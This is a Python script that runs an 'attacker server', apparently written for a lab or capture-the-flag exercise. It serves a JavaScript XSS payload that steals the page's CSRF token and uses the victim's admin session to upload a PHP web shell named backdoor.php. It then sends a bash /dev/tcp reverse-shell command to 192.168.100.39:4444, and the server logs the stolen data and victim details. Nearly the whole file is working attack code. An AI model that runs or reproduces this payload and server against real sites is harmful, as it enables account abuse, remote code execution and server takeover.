#!/usr/bin/env python3
"""
Attacker Server - Handles:
1. Serving XSS payloads
2. Receiving stolen data (cookies, CSRF tokens)
3. Managing reverse shell connections
"""

from http.server import HTTPServer, BaseHTTPRequestHandler
import json
import urllib.parse
import subprocess
import os
from datetime import datetime
import base64

class AttackerHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        # Silence default logging
        pass
    
    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        
        # Serve the XSS payload
        if parsed.path == '/payload':
            self.send_response(200)
            self.send_header('Content-Type', 'text/html')
            self.end_headers()
            
            # This payload will:
            # 1. Steal CSRF token
            # 2. Upload a web shell via the admin panel
            # 3. Report back when done
            payload = """
            <script>
            // Step 1: Get CSRF token from page
            function getCsrfToken() {
                const tokenElement = document.querySelector('.csrf-token, [id="csrf-token"]');
                if (tokenElement) {
                    return tokenElement.textContent.trim();
                }
                // Fallback: look for it in hidden inputs
                const hidden = document.querySelector('input[name="csrf_token"]');
                if (hidden) return hidden.value;
                return '';
            }
            
            // Step 2: Create a web shell PHP file
            function uploadWebShell() {
                const csrf = getCsrfToken();
                
                // The PHP web shell - simple command execution
                const shellContent = `<?php 
                    if (isset($_REQUEST['cmd'])) {
                        echo system($_REQUEST['cmd']);
                    }
                    if (isset($_FILES['file'])) {
                        move_uploaded_file($_FILES['file']['tmp_name'], 
                            $_FILES['file']['name']);
                        echo 'File uploaded successfully!';
                    }
                ?>`;
                
                // Create a Blob with the shell content
                const blob = new Blob([shellContent], { type: 'application/x-php' });
                
                // Create FormData for file upload
                const formData = new FormData();
                formData.append('shell', blob, 'backdoor.php');
                formData.append('csrf_token', csrf);
                
                // Upload the shell using the admin form
                fetch('/upload', {
                    method: 'POST',
                    body: formData,
                    credentials: 'include'  // Include cookies (admin session)
                }).then(response => {
                    // Step 3: Report success back to attacker
                    fetch('http://192.168.100.39:8000/upload-success?shell=backdoor.php', {
                        mode: 'no-cors'
                    });
                    
                    // Step 4: Send a command to get reverse shell
                    setTimeout(() => {
                        // Trigger the reverse shell
                        const cmd = encodeURIComponent('bash -c "bash -i >& /dev/tcp/192.168.100.39/4444 0>&1"');
                        fetch('uploads/backdoor.php?cmd=' + cmd, {
                            mode: 'no-cors'
                        });
                    }, 2000);
                });
            }
            
            // Execute when page loads
            uploadWebShell();
            </script>
            """
            
            self.wfile.write(payload.encode())
            
        # Serve the reverse shell listener status page
        elif parsed.path == '/status':
            self.send_response(200)
            self.send_header('Content-Type', 'text/html')
            self.end_headers()
            self.wfile.write(b"""
            <html>
            <body>
                <h1>Attacker Server Status</h1>
                <p>Payload served. Waiting for victim...</p>
                <pre id="logs"></pre>
                <script>
                    setInterval(() => {
                        fetch('/logs')
                            .then(r => r.text())
                            .then(data => {
                                document.getElementById('logs').textContent = data;
                            });
                    }, 1000);
                </script>
            </body>
            </html>
            """)
        
        # Receive logged data
        elif parsed.path == '/upload-success':
            self.send_response(200)
            self.end_headers()
            params = urllib.parse.parse_qs(parsed.query)
            shell_file = params.get('shell', ['unknown'])[0]
            self.log_attack('Web Shell Uploaded', f'Shell file: {shell_file}')
            self.wfile.write(b'OK')
            
        elif parsed.path == '/logs':
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain')
            self.end_headers()
            if os.path.exists('attack_log.txt'):
                with open('attack_log.txt', 'r') as f:
                    self.wfile.write(f.read().encode())
            else:
                self.wfile.write(b'No logs yet...')
        
        else:
            self.send_response(404)
            self.end_headers()
    
    def do_POST(self):
        parsed = urllib.parse.urlparse(self.path)
        content_length = int(self.headers.get('Content-Length', 0))
        post_data = self.rfile.read(content_length)
        
        # Handle stolen data
        if parsed.path == '/steal-data':
            try:
                # Try JSON
                data = json.loads(post_data)
            except:
                # Try form data
                data = urllib.parse.parse_qs(post_data.decode('utf-8'))
            
            self.log_attack('Stolen Data', json.dumps(data, indent=2))
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b'OK')
        
        else:
            self.send_response(404)
            self.end_headers()
    
    def log_attack(self, title, data):
        log_entry = f"""
        ========================================
        [{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {title}
        IP: {self.client_address[0]}
        User-Agent: {self.headers.get('User-Agent', 'Unknown')}
        Data: {data}
        ========================================
        """
        
        print(log_entry)
        with open('attack_log.txt', 'a') as f:
            f.write(log_entry)

if __name__ == '__main__':
    server = HTTPServer(('0.0.0.0', 8000), AttackerHandler)
    print("=" * 50)
    print("ATTACKER SERVER RUNNING")
    print("=" * 50)
    print(f"Payload URL: http://192.168.100.39:8000/payload")
    print(f"Status Page: http://192.168.100.39:8000/status")
    print(f"Logs: attack_log.txt")
    print("=" * 50)
    print("Starting server... Press Ctrl+C to stop")
    server.serve_forever()
